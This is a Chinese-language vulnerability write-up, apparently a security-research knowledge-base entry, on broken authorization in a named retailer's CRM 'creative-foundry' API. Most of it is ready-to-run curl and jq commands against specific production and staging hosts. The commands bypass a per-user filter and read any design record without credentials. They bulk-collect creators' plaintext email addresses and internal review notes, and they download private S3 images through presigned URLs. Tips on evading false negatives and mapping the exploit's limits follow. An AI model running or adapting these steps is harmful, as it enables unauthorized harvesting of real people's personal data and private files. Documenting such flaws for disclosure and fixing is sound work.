# KStore CRM creative-foundry：detail 端点零凭据直读 + 响应内预签名 URL 外带私有 S3 素材

## 0. 一句话结论

`/v1/b2c/creative-foundry/` 子树在 CRM 后端（prod/stage 同代码）上对象级授权失效：

- **列表** `GET /designs`：标量 `creatorUserId=<他人 id>` 会被 403 拦（控制真实存在）；但 `creatorUserId[]=<任意值>`、`creatorUserId=`（空）、`creatorUserId` 缺省三种形态都会让「只能查自己」的过滤器**整体不生效**，回落为无过滤全量列表。
- **详情** `GET /designs/{designId}`：无需任何绕过（不需要 creatorUserId、不需要数组语法、不需要 Cookie/Authorization），任意 designId 直接 200。
- 两条路径都返回 `creatorUserId`、创作者**明文真实邮箱** `emailAddress`、`royaltyPercentageSnap`、`archiveReason` / `rejectionReason`，以及 `platform-exlr8-private-bucket` 的 **AWS4 预签名 URL**；实测 900s 内可直接 GET 下载私有对象（PNG，最大 1.19MB）。

**上限**：写面、审核面、订单/券码/支付域全部 401/404 —— 本条拿不到卡、拿不到订单、拿不到后台权限。

## 1. 前置条件

| 项 | 要求 |
|---|---|
| 凭据 | 零账号 / 零 Cookie / 零 Authorization |
| 必备头 | `storeId: <store-slug>`（前端硬编码的公共租户头，实测不参与鉴权；缺 → 400，不是 403） |
| 网络 | 必须直连：`curl --noproxy '*'` 或 python `urllib` + `ProxyHandler({})`；本机 mitmproxy 会改写响应，是本类目标最常见的假阴性来源 |
| 主机 | prod: `prod-platform-<brand>-crm.<domain>`；stage: `stage-platform-<brand>-crm.<domain>`。不要打主站前端域（SPA 兜底 HTML 200） |
| 线索 | 端点契约来自前端 chunk：`grep -o 'b2c/creative-foundry/[a-z-]*' <chunk>.js` |

## 2. 端点与预期响应

| 请求 | 预期 | 含义 |
|---|---|---|
| `GET /v1/b2c/creative-foundry/designs`（无 storeId） | 400 `storeID header is required` | 参数校验先于鉴权 |
| `?creatorUserId=<他人uuid>&status=ARCHIVED` | **403** `Action not allowed` / stage `kstore users may only filter by their own id` | 标量形态控制生效（对照） |
| `?creatorUserId=null`（标量） | 403 | 同上 |
| `?creatorUserId=me` | 401 | 被当身份值处理 |
| `?creatorUserId[]=<任意>` / `?creatorUserId=` / 完全不传 | **200 全量** | 过滤器整体失效 |
| `GET /designs/{designId}` | **200 单条** | 详情无对象级校验 |
| 随机 uuid / 错 storeId | 404 `RECORD_NOT_FOUND` | 负控 |
| `POST /designs` / `POST|DELETE /designs/{id}/like` | 401 | 无写面 |

## 3. 复现步骤

### Step 0 对照：标量参数下授权真实生效

```bash
B=https://prod-platform-kstore-crm.kstore.global   # stage 换 stage-platform-...
S=kstore-global
curl -sS --noproxy '*' -o - -w '\n%{http_code} %{size_download}\n' \
  -H "storeId: $S" -H 'User-Agent: Mozilla/5.0' \
  "$B/v1/b2c/creative-foundry/designs?creatorUserId=<other-user-uuid>&status=ARCHIVED&limit=100"
# 期望：403 / 103B  {"error":"Action not allowed","errCode":"FORBIDDEN"}
# stage 期望：403 / 129B {"error":"kstore users may only filter by their own id","errCode":"FORBIDDEN"}
```

### Step 1 列表绕过（三种等效）

```bash
# 1a 数组语法
curl -sS --noproxy '*' -H "storeId: $S" \
  "$B/v1/b2c/creative-foundry/designs?creatorUserId%5B%5D=x&status=ARCHIVED&limit=1000" \
  -o list_array.json -w '%{http_code} %{size_download}\n'
# 1b 置空
curl -sS --noproxy '*' -H "storeId: $S" \
  "$B/v1/b2c/creative-foundry/designs?creatorUserId=&status=ARCHIVED&limit=1000" \
  -o list_empty.json -w '%{http_code} %{size_download}\n'
# 1c 完全不传（最能说明根因）
curl -sS --noproxy '*' -H "storeId: $S" \
  "$B/v1/b2c/creative-foundry/designs?status=ARCHIVED&limit=1000" \
  -o list_plain.json -w '%{http_code} %{size_download}\n'

# 三次响应体应逐字节一致（同一数据集）
md5sum list_array.json list_empty.json list_plain.json
```

观测（2026-11-10）：prod 200 / 11816B / items=10；stage 200 / 73624~73576B / items=46。逐条含 `creatorUserId` + `emailAddress` 明文。

### Step 2 分页抓满 & 切 status 拿额外数据集

```bash
# limit=20 + cursor：第一页返回 pagination.nextCursor，原样拼到下一页；hasMore=false 或 nextCursor 空即结束
# 实测三页取满 stage 46 条
curl -sS --noproxy '*' -H "storeId: $S" \
  "$B/v1/b2c/creative-foundry/designs?status=ARCHIVED&limit=20"
curl -sS --noproxy '*' -H "storeId: $S" \
  "$B/v1/b2c/creative-foundry/designs?status=ARCHIVED&limit=20&cursor=<nextCursor>"

# 合法 status 只有 ARCHIVED / REJECTED / GOAL_MET / 空；拼错直接 400 invalid status filter
curl -sS --noproxy '*' -H "storeId: $S" \
  "$B/v1/b2c/creative-foundry/designs?status=REJECTED&limit=1000"
# stage: 200 / 16675B / items=11，独有 rejectionReason（内部审核原文："Test is failed" / "Duplicate" / "not needed" / "Not looking GOOD"）
```

### Step 3 详情端点零绕过直读

```bash
curl -sS --noproxy '*' -H "storeId: $S" \
  "$B/v1/b2c/creative-foundry/designs/<any-design-id>" -w '\n%{http_code} %{size_download}\n'
# prod 实测 200 / 915B：
# {"design":{"designId":"...","creatorUserId":"...","title":"...","status":"ARCHIVED",
#  "royaltyPercentageSnap":10,"archiveReason":"ADMIN_REMOVED","emailAddress":"<redacted>",...},
#  "creatorName":"...","likedByMe":false}
# stage 抽测 6/6 任意 designId 全部 200（含 REJECTED 记录）
```

负控：随机 uuid → 404 `RECORD_NOT_FOUND`；`storeId=zz-rand-store` → 404；不带 storeId → 400 `Invalid request`。

### Step 4 预签名 URL → 私有 S3 对象下载（本条真正的外带面）

响应里的 `frontImageUrl` 是 `platform-exlr8-private-bucket`（ap-south-1）的 AWS4 预签名 URL，形如：

```
https://s3.ap-south-1.amazonaws.com/platform-exlr8-private-bucket/<key>
  ?X-Amz-Algorithm=AWS4-HMAC-SHA256
  &X-Amz-Credential=ASIA...<REDACTED>/<date>/ap-south-1/s3/aws4_request
  &X-Amz-Date=...
  &X-Amz-Expires=900
  &X-Amz-SignedHeaders=host
  &X-Amz-Security-Token=<REDACTED>
  &X-Amz-Signature=<REDACTED>
```

```bash
# 从列表/详情响应里抽出所有预签名 URL，趁 900s 有效立刻下载
jq -r '.. | .frontImageUrl? // empty' list.json | sort -u > urls.txt
i=0
while read -r u; do
  i=$((i+1))
  curl -sS --noproxy '*' -o "obj_$i.bin" -w "%{http_code} %{size_download} %{content_type}\n" "$u"
  file "obj_$i.bin"   # 期望 PNG image data
done < urls.txt
```

判据/对照：

- 预签名 URL GET → 200，`Content-Type: image/png`，magic `\x89PNG\r\n\x1a\n`；实测 4 个对象 1091089B / 996000B / 1192442B / 925163B。
- 同桶**未签名**的同 key（响应里另一字段 `frontAssetImageUrl`）→ 403 `AccessDenied` ⇒ 私有桶本身不公开，是预签名在放行。
- 桶根 `?list-type=2` → 403 `AccessDenied` ⇒ 不可列举，只能取响应里已给出的 key。
- URL 900s 过期后 → 403（SignatureDoesNotMatch / AccessDenied），需重新发一次 design 请求换新 URL；**不要改 host / 路径 / query，签名与它们绑定**。

### Step 5 边界确认（别把精力浪费在写面）

```bash
curl -sS -o /dev/null -w 'POST designs=%{http_code}\n' --noproxy '*' -X POST \
  -H "storeId: $S" -H 'Content-Type: application/json' -d '{}' \
  "$B/v1/b2c/creative-foundry/designs"
for p in /v1/admin/creative-foundry/designs /v1/moderation/designs /v1/creative-foundry/designs \
         /v1/b2c/creative-foundry/designs/<id>/approve /v1/b2c/creative-foundry/designs/<id>/publish; do
  printf '%-70s ' "$p"
  curl -sS -o /dev/null -w '%{http_code}\n' --noproxy '*' -H "storeId: $S" "$B$p"
done
```

实测：POST /designs 401；like POST/DELETE 401；`/v1/admin|moderation|creative-foundry/*` 401；approve/reject/publish/archive/votes/comments/royalty/orders 404；`/v1/b2c/` 其余 60+ 业务关键词（orders/vouchers/coupons/giftcards/cart/checkout/payment/wallet/kyc/redeem…）全 401，只有 creative-foundry 子树被 carve out。

## 4. 数据面（泄露字段）

| 字段 | 说明 |
|---|---|
| `designId` / `creatorUserId` | UUID，可做详情主键与横向关联 |
| `emailAddress` | 创作者真实邮箱，明文（stage 一次 46 条含 4 个内部员工域邮箱 + 多个外部 Gmail） |
| `royaltyPercentageSnap` | 版税率快照 |
| `archiveReason` | `ADMIN_REMOVED` / `VOTING_EXPIRED` / `REMOVED_FROM_STORE` |
| `rejectionReason` | 内部审核原文（仅 REJECTED） |
| `frontImageUrl` | **预签名 S3 URL（900s）** |
| `frontAssetImageUrl` | 同 key 未签名 URL（403，可作对照） |
| `linkedStoreProduct` | `{storeId, productId}` → 可关联 `/v1/stores/{slug}/products` |

旁证（不是获卡）：`linkedStoreProduct.productId` 能在 `GET /v1/stores/kstore-global/products?limit=300`（200 / 467068B / 91 商品）中命中，`creativeFoundryDesignId` 建立设计→商品映射（sellingPrice=1000 / mrp=1000 / stock=0 / denomination INR 1000）；未取得任何券码、卡号、PIN。

## 5. 判据

| 观测 | 结论 |
|---|---|
| 标量 creatorUserId → 403，数组/空/缺省 → 200 且三者响应体一致 | 「只能查自己」的过滤器整体未生效，不是某个值被命中 |
| detail 任意 id → 200，随机 id → 404 | 详情端点无对象级授权（404 只是记录不存在） |
| 同前缀兄弟路由 /v1/b2c/* → 401 | 是 creative-foundry 子树被 carve out，不是全站放开 |
| 预签名 200 vs 未签名 403 vs 桶根列举 403 | 私有桶确实私有，放行来自响应签发的临时凭证 |
| 写面 401 / 审核子路径 404 | 利用上限：只读 |

## 6. 失败常见原因

1. 用主站域名打：SPA 兜底 200 HTML → 误判成「有数据」。
2. 漏 `storeId` 头：400，不是「被鉴权拦截」。
3. `storeId` 用数字 id：404。
4. 走代理：响应被改写，200 变 403/502/000。
5. status 拼错：400 invalid status filter，不是空集；合法值只有 ARCHIVED/REJECTED/GOAL_MET/空。
6. 只测数组语法就收手：其实**不传该参数**同样全量，根因是过滤器未生效。
7. 以为详情要绕过：detail 端点不需要任何参数/语法，直接 GET。
8. 预签名 URL 放过期（>900s）或换 host/改 query：403，需重新取。
9. 想列举私有桶：403，不是可利用面；只能下载响应里给出的 key。

## 7. 与同后端其它条目的关系

- kb#861：`/designs` 列表**路由级漏鉴权**（storeId 头 + status 枚举 + PII）。本条在其之上补：数组/空/缺参三态同一根因、detail 端点零绕过、以及**预签名 S3 真实外带**。
- kb#1282：数组参数绕过 IDOR 的通用判据（context，无正文）。
- kb#1064：status 白名单与 REJECTED 评审意见增量。
- 本条差异：把「读元数据」推进到「下载私有桶对象原文件」，并给出 200/403 对照与 900s 时效约束。

## 8. 证伪条件

- 带正确 storeId 后列表恒 403/401 ⇒ 缺口不成立。
- detail 任意 id 返回 403 ⇒ 详情对象级校验已补。
- 响应内不再出现 `frontImageUrl` 预签名 URL，或未签名同 key 也 200 ⇒ S3 外带面不成立（后者反而说明桶公开，是另一个问题）。
- 预签名 GET 恒 403 ⇒ 桶策略/STS 已修，仅剩元数据泄露。